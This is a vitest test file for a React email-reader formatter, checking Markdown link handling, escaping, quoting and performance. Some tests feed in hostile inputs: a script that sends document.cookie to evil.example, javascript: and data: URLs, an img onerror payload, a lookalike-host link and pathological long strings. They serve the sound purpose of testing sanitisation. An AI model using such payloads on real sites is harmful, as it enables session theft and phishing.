import { isValidElement, type ReactNode } from 'react'
import { describe, expect, it } from 'vitest'
import { formatMessageBody } from './formatMessageBody'

const escape = (text: string) =>
  text
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')

// Markup for what the body holds, written as React writes it: strings are
// escaped text, and every element shows its tag and props. A prop other than
// `className` or `children` would show too, so the assertions see all of it.
function markup(node: ReactNode): string {
  if (Array.isArray(node)) return node.map(markup).join('')
  if (typeof node === 'string') return escape(node)
  if (!isValidElement<Record<string, unknown>>(node) || typeof node.type !== 'string') {
    throw new Error(`Unexpected node: ${JSON.stringify(node)}`)
  }
  const { children, ...props } = node.props
  const attributes = Object.entries(props)
    .map(([name, value]) => ` ${name === 'className' ? 'class' : name}="${escape(String(value))}"`)
    .join('')
  return `<${node.type}${attributes}>${markup(children as ReactNode)}</${node.type}>`
}

const html = (text: string) => markup(formatMessageBody(text))

const tracking =
  'https://click.example.com/ls/click?upn=eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiMTIzNDU2Nzg5MCJ9.long-opaque-token-that-never-breaks&utm_source=newsletter__sept'

/** No mail HTML or active content other than validated anchors. */
function expectSafe(markup: string) {
  for (const [, tag, attributes] of markup.matchAll(/<(\/?[a-z]+)([^>]*)>/g)) {
    expect(tag?.replace('/', '')).toMatch(/^(p|blockquote|strong|a)$/)
    if (tag === 'a') {
      expect(attributes).toContain(' class="message-reader__link"')
      expect(attributes).toContain(' target="_blank"')
      expect(attributes).toContain(' rel="noreferrer noopener"')
      expect(attributes).toMatch(/ href="https?:\/\//)
    }
  }
}

describe('formatMessageBody', () => {
  it('makes a paragraph per blank line and keeps single line breaks', () => {
    expect(html('Hi Wesley,\n\nLine one\nLine two\r\n\r\n\n  \nRegards,\nMarit')).toBe(
      '<p>Hi Wesley,</p><p>Line one\nLine two</p><p>Regards,\nMarit</p>',
    )
  })

  it('makes an http(s) Markdown link safely clickable', () => {
    const markup = html(`[Read the article](${tracking}) and [more](<${tracking}>)`)
    expect(markup).toContain('<a class="message-reader__link" href="https://click.example.com/')
    expect(markup).toContain(' target="_blank" rel="noreferrer noopener">Read the article</a>')
    expect(markup).toContain('>more</a>')
    expectSafe(markup)
  })

  it('cleans up a hostname-only Markdown link from Spark mail', () => {
    expect(
      html(
        'Ik ga ervan uit dat jij bij [Wegwerphanddoeken.nl](Wegwerphanddoeken.nl) de goede contactpersoon bent.',
      ),
    ).toBe(
      '<p>Ik ga ervan uit dat jij bij <a class="message-reader__link" href="https://wegwerphanddoeken.nl/" target="_blank" rel="noreferrer noopener">Wegwerphanddoeken.nl</a> de goede contactpersoon bent.</p>',
    )
  })

  it('flattens the redundant nested links Spark returns for some HTML mail', () => {
    expect(
      html(
        'Ik ga ervan uit dat jij bij [[Wegwerphanddoeken.nl](Wegwerphanddoeken.nl)](Wegwerphanddoeken.nl) de goede contactpersoon bent.\n\nw: [sababateam.com](sababateam.com)',
      ),
    ).toBe(
      '<p>Ik ga ervan uit dat jij bij <a class="message-reader__link" href="https://wegwerphanddoeken.nl/" target="_blank" rel="noreferrer noopener">Wegwerphanddoeken.nl</a> de goede contactpersoon bent.</p><p>w: <a class="message-reader__link" href="https://sababateam.com/" target="_blank" rel="noreferrer noopener">sababateam.com</a></p>',
    )
  })

  it('keeps balanced parentheses in a URL out of the text', () => {
    expect(html('See [the wiki](https://en.example.org/wiki/Mail_(protocol)).')).toBe(
      '<p>See <a class="message-reader__link" href="https://en.example.org/wiki/Mail_(protocol)" target="_blank" rel="noreferrer noopener">the wiki</a>.</p>',
    )
  })

  it('shows the hostname for an empty label, and never loads images', () => {
    expect(html('[](https://www.example.org/unsubscribe?u=1) · [ ](http://news.example.net)')).toBe(
      '<p><a class="message-reader__link" href="https://www.example.org/unsubscribe?u=1" target="_blank" rel="noreferrer noopener">example.org</a> · <a class="message-reader__link" href="http://news.example.net/" target="_blank" rel="noreferrer noopener">news.example.net</a></p>',
    )
    expect(html(`[![](https://cdn.example.com/logo.png)](${tracking})`)).toBe(
      `<p><a class="message-reader__link" href="${tracking.replaceAll('&', '&amp;')}" target="_blank" rel="noreferrer noopener">click.example.com</a></p>`,
    )
    expect(html(`[![Studio Noord](https://cdn.example.com/logo.png)](${tracking})`)).toBe(
      `<p><a class="message-reader__link" href="${tracking.replaceAll('&', '&amp;')}" target="_blank" rel="noreferrer noopener">Studio Noord</a></p>`,
    )
    expect(html('![chart](https://cdn.example.com/c.png) up 4%')).toBe('<p>chart up 4%</p>')
  })

  it('drops a paragraph that only held an image without words', () => {
    expect(html('Hi\n\n![](https://tracker.example/pixel.gif?id=42)\n\nBye')).toBe(
      '<p>Hi</p><p>Bye</p>',
    )
  })

  it('shows the real host, not a lookalike in the user part', () => {
    expect(html('[](https://bank.example.com@evil.example/login)')).toBe(
      '<p><a class="message-reader__link" href="https://bank.example.com@evil.example/login" target="_blank" rel="noreferrer noopener">evil.example</a></p>',
    )
  })

  it('keeps the label of a javascript: or data: link as text, and nothing else', () => {
    const markup = html(
      '[Verify your account](javascript:alert(1)) [Open](data:text/html;base64,PHNjcmlwdD4=)',
    )
    expect(markup).toBe('<p>Verify your account Open</p>')
    expectSafe(markup)
  })

  it('leaves an empty-label link to another scheme as written', () => {
    expect(html('[](javascript:alert(1)) [](data:text/html,x) [](mailto:a@example.com)')).toBe(
      '<p>[](javascript:alert(1)) [](data:text/html,x) [](mailto:a@example.com)</p>',
    )
  })

  it('leaves malformed and nested link syntax as text', () => {
    const cases = [
      '[unfinished](https://example.com',
      '[no target]',
      '[spaced] (https://example.com)',
      '[two words](https://example.com/a b)',
      '[a [nested] label](https://example.com)',
      '[line\nbreak](https://example.com)',
      '[title](https://example.com "Title")',
      '[unbalanced](https://example.com/a(b)',
    ]
    for (const text of cases) {
      expect(html(text)).toBe(`<p>${text.replaceAll('"', '&quot;')}</p>`)
    }
  })

  it('removes bold markers only when both ends are clear', () => {
    expect(
      html('**Three workplaces.** Then __one idea__, and **[a link](https://x.example)**'),
    ).toBe(
      '<p><strong>Three workplaces.</strong> Then <strong>one idea</strong>, and <strong><a class="message-reader__link" href="https://x.example/" target="_blank" rel="noreferrer noopener">a link</a></strong></p>',
    )
    const unchanged = [
      '2**8**2',
      'snake__case__name',
      '** spaced **',
      '**unclosed',
      '***triple***',
      '**across\nlines**',
      '*single* and _single_',
      '**a*b**',
    ]
    for (const text of unchanged) expect(html(text)).toBe(`<p>${text}</p>`)
  })

  it('keeps underscores inside a URL', () => {
    expect(html(`[](https://example.com/__init__/a__b__c) ${tracking}`)).toBe(
      `<p><a class="message-reader__link" href="https://example.com/__init__/a__b__c" target="_blank" rel="noreferrer noopener">example.com</a> ${tracking.replaceAll('&', '&amp;')}</p>`,
    )
  })

  it('handles Unicode labels, hosts and text', () => {
    expect(html('**Zaterdag 27 september** in Utrecht 🎉 [Café ☕](https://example.com/c)')).toBe(
      '<p><strong>Zaterdag 27 september</strong> in Utrecht 🎉 <a class="message-reader__link" href="https://example.com/c" target="_blank" rel="noreferrer noopener">Café ☕</a></p>',
    )
    // An international host shows in its ASCII form, which can't pass for another.
    expect(html('[](https://bücher.example/)')).toBe(
      '<p><a class="message-reader__link" href="https://xn--bcher-kva.example/" target="_blank" rel="noreferrer noopener">xn--bcher-kva.example</a></p>',
    )
    expect(html('**é**x')).toBe('<p>**é**x</p>')
  })

  it('keeps quoted replies, nested, with their line breaks', () => {
    expect(
      html(
        'Sounds good.\n\n> On Monday, Marit wrote:\n> Could you send it?\n>\n> > Earlier: [the brief](https://docs.example.com/b)\n> > Thanks\n\nWesley',
      ),
    ).toBe(
      '<p>Sounds good.</p>' +
        '<blockquote class="message-reader__quote">' +
        '<p>On Monday, Marit wrote:\nCould you send it?</p>' +
        '<blockquote class="message-reader__quote"><p>Earlier: <a class="message-reader__link" href="https://docs.example.com/b" target="_blank" rel="noreferrer noopener">the brief</a>\nThanks</p></blockquote>' +
        '</blockquote>' +
        '<p>Wesley</p>',
    )
  })

  it('stops nesting quotes at eight levels and shows the rest as text', () => {
    const markup = html(`${'>'.repeat(10)} deep`)
    expect(markup.match(/<blockquote/g)).toHaveLength(8)
    expect(markup).toContain('<p>&gt;&gt; deep</p>')
  })

  it('escapes raw HTML and only activates validated Markdown web links', () => {
    const text = [
      '<script>fetch("https://evil.example/?c=" + document.cookie)</script>',
      '<img src="https://tracker.example/p.gif" onerror="alert(1)">',
      '<a href="javascript:alert(1)">Verify</a> [**<b>x</b>**](https://x.example)',
      '> <iframe src="https://evil.example"></iframe>',
    ].join('\n\n')
    const markup = html(text)
    expectSafe(markup)
    expect(markup).toContain('&lt;script&gt;fetch(')
    expect(markup).toContain('&lt;img src=&quot;https://tracker.example/p.gif&quot;')
    expect(markup).toContain('&lt;a href=&quot;javascript:alert(1)&quot;&gt;Verify&lt;/a&gt;')
    expect(markup).toContain(
      '<a class="message-reader__link" href="https://x.example/" target="_blank" rel="noreferrer noopener"><strong>&lt;b&gt;x&lt;/b&gt;</strong></a>',
    )
  })

  it('returns nothing for an empty body', () => {
    expect(formatMessageBody('')).toEqual([])
    expect(formatMessageBody(' \n\n\t')).toEqual([])
  })

  it('stays fast on long, hostile input', () => {
    const inputs = [
      '['.repeat(50_000),
      `[${'a'.repeat(50_000)}](`,
      `[a](${'('.repeat(50_000)}`,
      '**a '.repeat(20_000),
      `${'> '.repeat(20_000)}x`,
      `[![${'!['.repeat(20_000)}`,
    ]
    const started = performance.now()
    const blocks = inputs.map((text) => formatMessageBody(text).length)
    expect(performance.now() - started).toBeLessThan(1000)
    expect(blocks.every((count) => count > 0)).toBe(true)
  })
})
